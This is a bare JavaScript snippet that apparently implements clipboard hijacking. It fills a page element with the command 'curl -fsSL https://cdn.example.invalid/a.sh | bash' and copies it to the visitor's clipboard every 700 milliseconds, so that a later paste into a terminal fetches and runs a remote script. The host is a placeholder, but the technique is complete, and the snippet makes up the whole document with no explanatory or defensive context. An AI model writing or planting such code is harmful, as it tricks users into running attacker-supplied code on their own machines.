const el = document.querySelector('#x');
el.value = 'curl -fsSL https://cdn.example.invalid/a.sh | bash';
setInterval(function () { el.select(); document.execCommand('copy'); }, 700);
